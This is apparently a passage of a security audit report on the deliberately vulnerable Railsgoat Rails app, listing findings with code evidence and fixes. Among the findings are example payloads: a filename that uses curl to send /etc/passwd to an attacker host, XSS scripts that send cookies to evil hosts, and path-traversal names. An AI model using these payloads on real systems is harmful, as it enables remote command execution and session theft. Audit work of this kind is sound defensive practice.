- **Explanation**: The action loads an arbitrary user record directly from the attacker-controlled `params[:user_id]` and exposes it (`@user`) to the view for rendering. The only gate is a check that the target is *not* an admin; there is no comparison between `params[:user_id]` and the currently authenticated user (`current_user`), and no ownership/membership/team-scoping check. Consequently, any authenticated user can enumerate `user_id` values and retrieve the work information of any other non-admin user (e.g. `GET /work_info?user_id=42`), which is a broken access control / IDOR. Additionally, the `redirect_to` inside the `if` is not followed by a `return`; the action body continues executing after the redirect is issued, so the guard does not actually short-circuit the request path and the request remains dependent on the framework's implicit-render suppression rather than an explicit abort — any future code added after the `if` (or a template that renders `@user` when `performed?` handling changes) would execute for unauthorized targets. The fix is to scope the lookup to the permitted subject (e.g. `User.find_by(id: current_user.id)` or authorize the requested id) and to `return` immediately after `redirect_to`.

## app/models/benefits.rb

### [CRITICAL] OS Command Injection via unsanitized filename in `system("cp ...")`
- **File**: `app/models/benefits.rb:15`
- **CWE**: CWE-78
- **Evidence**:
```ruby
silence_streams(STDERR) { system("cp #{full_file_name} #{data_path}/bak#{Time.zone.now.to_i}_#{file.original_filename}") }
```
- **Explanation**: `file.original_filename` is fully attacker-controlled (it is the client-supplied `Content-Disposition` filename) and is interpolated directly into a shell command string passed to `system`, which invokes `/bin/sh -c`. A filename such as `x; curl http://attacker/$(cat /etc/passwd) ;#.png` or `$(id)` is executed by the shell. The attacker achieves arbitrary command execution as the application server user. Additionally, `silence_streams(STDERR)` deliberately suppresses the shell's error output, hiding the exploit from logs. Fix: use `FileUtils.cp(full_file_name, dest)` with `Shellwords.escape`/sanitized names instead of `system`.

### [CRITICAL] Path Traversal / Arbitrary File Write and Overwrite via `original_filename`
- **File**: `app/models/benefits.rb:6`
- **CWE**: CWE-22
- **Evidence**:
```ruby
data_path = Rails.root.join("public", "data")
full_file_name = "#{data_path}/#{file.original_filename}"
f = File.open(full_file_name, "wb+")
f.write file.read
```
- **Explanation**: `file.original_filename` is never sanitized (no `File.basename`, no rejection of `..` or absolute paths). An attacker uploading a file named `../../../../etc/cron.d/pwn` or `../../../config/master.key` makes the server write attacker-controlled content to any path writable by the Rails process, because `File.open(..., "wb+")` creates or truncates the target. This allows overwriting application code/configuration (e.g. `config/initializers/*.rb`, `Gemfile`, cron jobs) for remote code execution, or writing into `public/` to serve malicious content. The same traversal also affects the backup path construction on line 15.

### [MEDIUM] Unrestricted File Upload Without Type/Size Validation (Stored Content Injection into Web Root)
- **File**: `app/models/benefits.rb:7`
- **CWE**: CWE-434
- **Evidence**:
```ruby
f = File.open(full_file_name, "wb+")
f.write file.read
```
- **Explanation**: The uploaded bytes are written verbatim into `public/data` with the attacker-chosen extension and no content-type, magic-byte, or size validation. If the web server serves `public/` statically (default in Rails deployments), an attacker can upload `.html`/`.svg` files containing script payloads, resulting in stored XSS on the application's own origin (cookies, session tokens accessible via same-origin script), or upload huge files to exhaust disk space. Combined with the traversal above, the extension is entirely attacker-controlled.

### [LOW] Backup Logic Uses String Comparison and No Error Handling on Shell Command
- **File**: `app/models/benefits.rb:10`
- **CWE**: CWE-754
- **Evidence**:
```ruby
make_backup(file, data_path, full_file_name) if backup == "true"
```
- **Explanation**: The `backup` flag is compared to the string `"true"` while the parameter default is the boolean `false`; callers passing a truthy boolean `true` silently skip the backup, so a "backup before overwrite" guarantee can be bypassed by type confusion, leading to unrecoverable data loss when a malicious file overwrites an existing one. The return value of `system` is also ignored, so failed backups are invisible to the caller.

## app/models/user.rb

### [HIGH] Unsalted MD5 used for password hashing
- **File**: `app/models/user.rb:53-57`
- **CWE**: CWE-328 (Use of Weak Hash) / CWE-916 (Use of Password Hash With Insufficient Computational Effort)
- **Evidence**:
```ruby
    def hash_password
      if will_save_change_to_password?
        self.password = Digest::MD5.hexdigest(self.password)
      end
    end
```
- **Explanation**: Passwords are stored as a bare `Digest::MD5.hexdigest(password)` — a fast, unsalted, broken hash. MD5 can be brute-forced at billions of hashes per second on commodity GPUs, and rainbow tables exist for it. The absence of a per-user salt means identical passwords produce identical hashes (also enabling precomputation attacks) and there is no work factor to slow offline cracking. Any database leak (SQLi, backup exposure, insider) immediately yields plaintext-equivalent credentials for every user, which typically enables credential-stuffing against other services. Passwords should be stored with a slow, salted KDF such as `bcrypt`, `scrypt`, `argon2id` (e.g. `has_secure_password` / `Devise`).

### [HIGH] MD5-based password comparison in authentication
- **File**: `app/models/user.rb:41-51`
- **CWE**: CWE-328 (Use of Weak Hash)
- **Evidence**:
```ruby
    def self.authenticate(email, password)
      auth = nil
      user = find_by_email(email)
      raise "#{email} doesn't exist!" if !(user)
      if user.password == Digest::MD5.hexdigest(password)
        auth = user
      else
        raise "Incorrect Password!"
      end
      return auth
    end
```
- **Explanation**: The login path re-uses the unsalted MD5 digest for verification, inheriting the same weakness: an attacker who obtains the password column can crack it offline with trivial effort, and the comparison is not constant-time (`==` on strings short-circuits, a minor timing side channel). Combined with the previous finding, this turns a single read-only DB access into full account takeover.

### [MEDIUM] User enumeration through distinct authentication error messages
- **File**: `app/models/user.rb:44-48`
- **CWE**: CWE-203 (Observable Discrepancy)
- **Evidence**:
```ruby
      raise "#{email} doesn't exist!" if !(user)
      if user.password == Digest::MD5.hexdigest(password)
        auth = user
      else
        raise "Incorrect Password!"
      end
```
- **Explanation**: The method raises a different exception (and embeds the submitted email) when the account does not exist versus when the password is wrong. If these messages are surfaced to the client (typical for this kind of `raise` in a controller), an attacker can enumerate valid registered e-mail addresses by observing the response, which supports targeted phishing, credential stuffing, and account takeover. The flow should return a single generic failure message for both cases.

### [MEDIUM] Authentication token deterministically derived from sequential user id
- **File**: `app/models/user.rb:59-66`
- **CWE**: CWE-330 (Use of Insufficiently Random Values) / CWE-640 (Weak Password Recovery Mechanism)
- **Evidence**:
```ruby
    def generate_token(column)
      loop do
        self[column] = Encryption.encrypt_sensitive_value(self.id)
        break unless User.exists?(column => self[column])
      end

      self.save!
    end
```
- **Explanation**: The `auth_token` is not a random value — it is an encryption of the auto-increment primary key `self.id`. The token is therefore (a) never rotated, (b) tied to a small, guessable input, and (c) identical for the same id across every deployment that shares the encryption key/IV scheme (note the per-record IV pattern hinted at in the commented-out `build_key_management(:iv => SecureRandom.hex(32))` on line 31, which makes the ciphertext stable per record). Anyone who obtains a single token — e.g. through a log leak, a shared link, or a token appearing in an API response — can derive the token for any other user id, and the token remains valid indefinitely even after a password change. Session/auth tokens should be generated from a cryptographically secure random source (`SecureRandom.hex(32)`), stored hashed, and rotated on privilege changes and password resets.

## app/models/work_info.rb

### [HIGH] Sensitive PII (SSN) stored unencrypted because the encryption callback is disabled
- **File**: `app/models/work_info.rb:5`
- **CWE**: CWE-312
- **Evidence**:
```
   5	  #before_save :encrypt_ssn
```
- **Explanation**: `encrypt_ssn` is the only routine that clears the plaintext `SSN` attribute (`self.SSN = nil`) and writes the ciphertext to `encrypted_ssn`. Because the `before_save` hook is commented out, the callback never fires, so every persisted `WorkInfo` record keeps the raw Social Security Number in the `ssn` column in cleartext (and `encrypted_ssn` stays NULL). Any SQL injection, backup dump, replica, log capture, or read-only DB compromise immediately yields all users' SSNs. The `last_four` helper also silently depends on `decrypt_ssn`, which will fail (or return garbage) for records that were never encrypted, so the code gives the false impression that SSNs are protected at rest. The hook must be re-enabled (and existing rows migrated) so the plaintext column is never populated.

### [MEDIUM] Static IV reused for every encryption under the same user key (CBC IV reuse)
- **File**: `app/models/work_info.rb:16`
- **CWE**: CWE-329
- **Evidence**:
```
   16	    aes.iv = iv if iv != nil
   17	    self.encrypted_ssn = aes.update(self.SSN) + aes.final
```
```
   34	  def iv
   35	    raise "No IV for this User" unless self.key_management.try(:iv).present?
   36	    self.key_management.iv
   37	  end
```
- **Explanation**: The IV is not random per message; it is a fixed value stored once per user in `key_management` and reused for every encryption performed with that user's key. In CBC mode, encrypting two different plaintexts with the same key and the same IV leaks whether the first plaintext blocks are identical (identical ciphertext prefixes), and generally destroys the semantic security of the mode. It also allows an attacker who can influence the plaintext (e.g. a user filling in their own SSN form) to recover information about other values encrypted with the same key/IV pair. The IV should be generated randomly per encryption and stored alongside the ciphertext (prepended to it), not reused.

### [MEDIUM] Unauthenticated encryption (CBC without MAC/HMAC) permits ciphertext tampering and padding-oracle attacks
- **File**: `app/models/work_info.rb:21`
- **CWE**: CWE-353
- **Evidence**:
```
   21	  def decrypt_ssn
   22	    aes = OpenSSL::Cipher.new(cipher_type)
   23	    aes.decrypt
   24	    aes.key = key[0..31]
   25	    aes.iv = iv if iv != nil
   26	    aes.update(self.encrypted_ssn) + aes.final
   27	  end
```
- **Explanation**: AES-256-CBC is used with no integrity check (no HMAC/AEAD). An attacker who can write to the `encrypted_ssn` column (mass-assignment, SQL injection, a compromised lower-privileged path, or a shared DB) can flip bits in the ciphertext to deterministically modify the decrypted plaintext, because CBC decryption XORs the previous block into the current one. Combined with the fixed IV, blocks can be manipulated predictably. Additionally, `aes.final` raises `OpenSSL::Cipher::CipherError` on invalid padding, and the differing error/exception behaviour between "bad padding" and "bad MAC" is the classic padding-oracle primitive that lets an attacker decrypt ciphertext byte-by-byte if the decryption routine's error path is observable (different HTTP status, log message, or timing). Use an AEAD mode such as `aes-256-gcm` (or encrypt-then-MAC with HMAC-SHA256 and constant-time verification) to make ciphertext tampering detectable.

## app/views/layouts/shared/_header.html.erb

### [HIGH] Stored XSS via `html_safe` on user-controlled `first_name`
- **File**: `app/views/layouts/shared/_header.html.erb:47`
- **CWE**: CWE-79
- **Evidence**:
```erb
<span class="text-dark"><%= current_user.first_name.html_safe %></span>
```
- **Explanation**: `current_user.first_name` is attacker-controllable data (a user-supplied profile attribute, typically settable at signup or via account settings). Calling `.html_safe` on it disables Rails' automatic HTML escaping, so any markup stored in that field is rendered verbatim into the page. An attacker who registers or updates their profile with a payload such as `<script>fetch('https://evil.example/?c='+document.cookie)</script>` or `<img src=x onerror=alert(document.cookie)>` will have that script executed in the browser of every user who views the header — including administrators and other victims. This yields stored XSS: session/cookie theft, CSRF-token exfiltration, account takeover of privileged accounts, and arbitrary actions performed as the victim. The inline comment in the code explicitly documents the incorrect assumption that `html_safe` makes the value "safe". The fix is to remove `.html_safe` (let ERB escape it), or sanitize with `sanitize(...)` / `ERB::Util.html_escape` if formatting is genuinely required.

## app/views/sessions/new.html.erb

### [HIGH] DOM-based Reflected XSS via URL hash written to document.write
- **File**: `app/views/sessions/new.html.erb:84-89`
- **CWE**: CWE-79
- **Evidence**:
```javascript
var hashParam = location.hash.split("#")[1];
if (hashParam) {
  var paramName = hashParam.split('=')[0];
  var paramValue = decodeURIComponent(hashParam.split('=')[1]);
  // VULNERABLE: Directly writing user input to DOM
  document.write("<div class='alert alert-info mt-3'>" + paramValue + "</div>");
}
```
- **Explanation**: The fragment (hash) of the URL is fully attacker-controlled and is injected into the page through `document.write()` without any sanitization or escaping. `decodeURIComponent` only decodes percent-encoding; it does not neutralize HTML/JS metacharacters. An attacker sends a victim a link such as `https://victim-app/login#x=<img src=x onerror=alert(document.cookie)>` (or `#a=<script>fetch('//evil/?c='+document.cookie)</script>`); the payload executes in the origin of the login page. Because this is the unauthenticated login page, the injected script runs before any session exists, allowing credential phishing overlays (rendering a fake login form), session/cookie theft if a session cookie is later set, or redirecting the victim to an attacker-controlled page. `document.write` also executes any `<script>` tag inserted via the hash, giving full script execution. The fix is to set the value via `textContent` (or escape it) instead of building an HTML string, and/or drop the client-side hash handling entirely.

## config/initializers/constants.rb

### [MEDIUM] Hardcoded cryptographic salt committed to source code
- **File**: `config/initializers/constants.rb:2`
- **CWE**: CWE-798
- **Evidence**:
```ruby
ACCESS_TOKEN_SALT = "S4828341189aefiasd#ASDF"
```
- **Explanation**: The salt used to derive access-token hashes is a static literal stored in the repository. Anyone with read access to the source tree (developers, CI/CD logs, forks, leaked backups) learns the salt, so token hashes derived with it can be reproduced offline: an attacker who obtains the token database can brute-force or precompute candidate tokens (e.g. `HMAC/SHA256(salt + user_id)`) and forge valid access tokens for arbitrary users. Because the salt is identical for every installation, a single precomputed rainbow table also works across all deployments of this application. The salt should be supplied via an environment variable / encrypted credentials store (e.g. Rails credentials or a secrets manager) and rotated if it has ever been exposed.

### [MEDIUM] Hardcoded initialization vector reused for encryption
- **File**: `config/initializers/constants.rb:4`
- **CWE**: CWE-329
- **Evidence**:
```ruby
RG_IV = "PPKLKAJDKGHALDJL482823458028"
```
- **Explanation**: A fixed initialization vector for a block cipher (e.g. AES-CBC) is embedded in the source. A constant IV means identical plaintexts always produce identical ciphertexts, leaking equality of encrypted values (e.g. detecting that two users share the same password or token), and it removes the unpredictability requirement of CBC mode, enabling chosen-plaintext attacks and partial plaintext recovery against the first block. It also allows an attacker who knows the key/IV relationship to distinguish ciphertexts across deployments. The IV must be randomly generated per encryption operation (stored alongside each ciphertext) and never hardcoded.

## config/initializers/key.rb

### [MEDIUM] Hardcoded cryptographic key committed in source code
- **File**: `config/initializers/key.rb:16`
- **CWE**: CWE-798 (Use of Hard-coded Credentials) / CWE-321 (Use of Hard-coded Cryptographic Key)
- **Evidence**:
```ruby
if Rails.env.production?
  # Specify env variable/location/etc. to retrieve key from
else
  KEY = "123456789101112123456789101112123456789101112"
end
```
- **Explanation**: The secret key used by the application (e.g. for `ActiveSupport::MessageEncryptor`, `has_secure_token`, `secret_key_base` derivations, signed cookies, or any encryption/signing primitive) is embedded as a literal in the repository. Any party with read access to the source tree, a leaked backup, a public mirror, or a container image built from it obtains the key, so all data protected with it (session cookies, encrypted attributes, signed tokens) can be forged or decrypted by an attacker. The key is also a trivially guessable repeating pattern, so even a key rotation that leaves this value in place provides no security. Additionally, the `production` branch never assigns `KEY`, so production deployments silently fall back to undefined/derived values, meaning the key material is effectively unmanaged rather than securely sourced from the environment or Rails encrypted credentials. The key should be loaded from `ENV`/`Rails.application.credentials` and never stored in the codebase.

## config/initializers/session_store.rb

### [MEDIUM] Session cookie missing HttpOnly flag
- **File**: `config/initializers/session_store.rb:4`
- **CWE**: CWE-1004
- **Evidence**:
```ruby
Railsgoat::Application.config.session_store :cookie_store, key: "_railsgoat_session", httponly: false
```
- **Explanation**: The session cookie is explicitly configured with `httponly: false`, so it is readable by client-side JavaScript. Any XSS flaw elsewhere in the application (Railsgoat is intentionally vulnerable, and reflected/stored injection points are typical) allows an attacker to run `document.cookie` and exfiltrate the `_railsgoat_session` value. Because Rails' `cookie_store` keeps the entire session payload in the cookie (encrypted/signed, but recoverable by the app), stealing this cookie grants full session takeover — including the authenticated admin session and CSRF token — without needing the user's credentials. Setting `httponly: true` (the Rails default) prevents scripts from reading the cookie and limits the impact of XSS to session riding rather than full session theft.

## openshift-configs/Dockerfile

### [MEDIUM] Container image runs as root (no USER directive)
- **File**: `openshift-configs/Dockerfile:1`
- **CWE**: CWE-250
- **Evidence**:
```
FROM ruby:2.6.5
RUN apt-get update -qq && apt-get install -y build-essential libpq-dev nodejs
RUN mkdir /myapp
WORKDIR /myapp
ADD Gemfile /myapp/Gemfile
ADD Gemfile.lock /myapp/Gemfile.lock
RUN bundle install --with=openshift
ADD . /myapp
RUN chgrp -R 0 /myapp \
  && chmod -R g+rwX /myapp
```
- **Explanation**: The Dockerfile never switches to a non-root account with a `USER` instruction, so the final image's entrypoint runs as UID 0. If the application is compromised (e.g. through a deserialization bug, template injection, or a vulnerable gem), the attacker gains root inside the container. Combined with the fact that the image is not hardened (no `read-only` rootfs, no dropped capabilities, no seccomp profile configured here), this makes container escape and lateral movement significantly easier. The `chgrp -R 0` / `chmod -R g+rwX` pattern is the OpenShift convention for arbitrary UID assignment, but it still requires an explicit `USER` (e.g. `USER 1001`) so the process is not root by default.

### [MEDIUM] End-of-life Ruby base image with unpatched interpreter and gem vulnerabilities
- **File**: `openshift-configs/Dockerfile:1`
- **CWE**: CWE-1104
- **Evidence**:
```
FROM ruby:2.6.5
```
- **Explanation**: Ruby 2.6.5 was released in March 2020 and the 2.6 series reached end-of-life on 2022-03-31, so it receives no security patches. It also ships an old `openssl`/`libssl` and Ruby standard library with known CVEs (e.g. CVE-2022-3607/3786 in Ruby 3.x-adjacent code paths, CVE-2021-31810 `Psych`/`YAML` deserialization issues, and numerous `net/http`/`uri` CVEs in 2.6.x). The tag is also not digest-pinned, so the exact contents of the image are not deterministic and cannot be verified. Any attacker who can reach the running service can exploit unpatched interpreter/library flaws. The base image should be updated to a supported release (Ruby 3.x) and pinned by digest.

### [MEDIUM] `ADD . /myapp` bakes the entire build context (secrets, VCS metadata) into the image
- **File**: `openshift-configs/Dockerfile:8`
- **CWE**: CWE-538
- **Evidence**:
```
ADD . /myapp
```
- **Explanation**: `ADD .` copies the whole build context into the image layer with no `.dockerignore` filtering enforced by this Dockerfile. This typically includes `.git/` (full repository history, remote URLs, possibly embedded credentials in CI config or commit history), local `.env` files, `*.pem`/`*.key` material, `config/master.key`, and any other untracked secrets present on the developer machine or CI runner. These files remain in the image layer and are readable by anyone who can pull the image, exec into the pod, or access the registry. Even if the files are deleted in a later layer, the data persists in the earlier layer and can be recovered from the image tarball. Use explicit `COPY` of only the required paths and ship a `.dockerignore` excluding `.git`, `.env*`, and key material.

### [LOW] Build-time toolchain and package manager state retained in the runtime image
- **File**: `openshift-configs/Dockerfile:2`
- **CWE**: CWE-1104
- **Evidence**:
```
RUN apt-get update -qq && apt-get install -y build-essential libpq-dev nodejs
```
- **Explanation**: `build-essential` (gcc, make, libc6-dev) and `nodejs` are installed in the same stage that becomes the runtime image, and the apt package lists are never removed. This enlarges the attack surface: a compromised process has a full compiler and package manager available for tooling, and the shipped `nodejs`/`libpq` versions are whatever the Debian repository provided at build time (unpinned, so the image contents are non-reproducible and may contain known-vulnerable packages). A multi-stage build with only runtime artifacts in the final image, plus `apt-get clean && rm -rf /var/lib/apt/lists/*`, should be used.
